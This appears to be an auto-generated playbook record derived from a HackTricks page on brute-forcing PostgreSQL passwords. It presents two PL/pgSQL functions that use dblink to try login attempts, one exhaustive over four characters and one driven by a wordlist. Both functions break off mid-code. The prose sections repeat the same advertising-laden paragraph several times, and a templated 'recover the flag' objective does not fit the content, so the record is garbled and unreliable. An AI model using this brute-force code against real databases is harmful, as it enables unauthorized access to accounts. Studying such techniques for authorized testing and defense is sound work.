# PL/pgSQL Password Bruteforce

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BCA3BF964F30AA32`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/postgresql-injection/pl-pgsql-password-bruteforce.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/postgresql-injection/pl-pgsql-password-bruteforce.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Unknown
**Difficulty:** 

## Description

Here how you could perform a 4 chars password bruteforce: _Note that even brute-forcing 4 characters may take several minutes._ You could also download a wordlist and try only those passwords (dictionary attack): Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the SUBSCRIPTION PLANS! Discover The PEASS Family, our collection of exclusive NFTs Get the official PEASS & HackTricks swag Join the 💬 Discord group or the telegram group or follow me on Twitter 🐦@carlosp

## Concept

Here how you could perform a 4 chars password bruteforce: _Note that even brute-forcing 4 characters may take several minutes._ You could also download a wordlist and try only those passwords (dictionary attack): Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the SUBSCRIPTION PLANS! Discover The PEASS Family, our collection of exclusive NFTs Get the official PEASS & HackTricks swag Join the 💬 Discord group or the telegram group or follow me on Twitter 🐦@carlosp

## Objective

Reproduce the documented solution for PL/pgSQL Password Bruteforce and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Password Brute Force
- Password Brute Force (command 2)

## Phases

### exploitation: Password Brute Force

Here how you could perform a 4 chars password bruteforce: _Note that even brute-forcing 4 characters may take several minutes._ You could also download a wordlist and try only those passwords (dictionary attack): Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the S

Documented artifact:
//Create the brute-force function
CREATE OR REPLACE FUNCTION brute_force(host TEXT, port TEXT,
                                username TEXT, dbname TEXT) RETURNS TEXT AS
$$
DECLARE
    word TEXT;
BEGIN
    FOR a IN 65..122 LOOP
        FOR b IN 65..122 LOOP
            FOR c IN 65..122 LOOP
                FOR d IN 65..122 LOOP
                    BEGIN
                        word := chr(a) || chr(b) || chr(c) || chr(d);
                        PERFORM(SELECT * FROM dblink(' host=' || host ||
                                                    ' port=' || port ||
                                                    ' dbname=' || dbname ||
                                                    ' user=' || username ||
                                                    ' password=' || word,
                                                    'SELECT 1') 
                                                    RETURNS (i INT));

### exploitation: Password Brute Force (command 2)

Here how you could perform a 4 chars password bruteforce: _Note that even brute-forcing 4 characters may take several minutes._ You could also download a wordlist and try only those passwords (dictionary attack): Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Do you work in a cybersecurity company? Do you want to see your company advertised in HackTricks? or do you want to have access to the latest version of the PEASS or download HackTricks in PDF? Check the S

Documented artifact:
//Create the function
CREATE OR REPLACE FUNCTION brute_force(host TEXT, port TEXT,
                                username TEXT, dbname TEXT) RETURNS TEXT AS
$$
BEGIN
    FOR word IN (SELECT word FROM dblink('host={target_ip}
                                            user=name
                                            password=<REDACTED_SECRET>
                                            dbname=wordlists',
                                            'SELECT word FROM wordlist')
                                        RETURNS (word TEXT)) LOOP
        BEGIN
            PERFORM(SELECT * FROM dblink(' host=' || host ||
                                            ' port=' || port ||
                                            ' dbname=' || dbname ||
                                            ' user=' || username ||
                                            ' password=' || word,
                                            'SELECT 1')

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/postgresql-injection/pl-pgsql-password-bruteforce.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/postgresql-injection/pl-pgsql-password-bruteforce.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
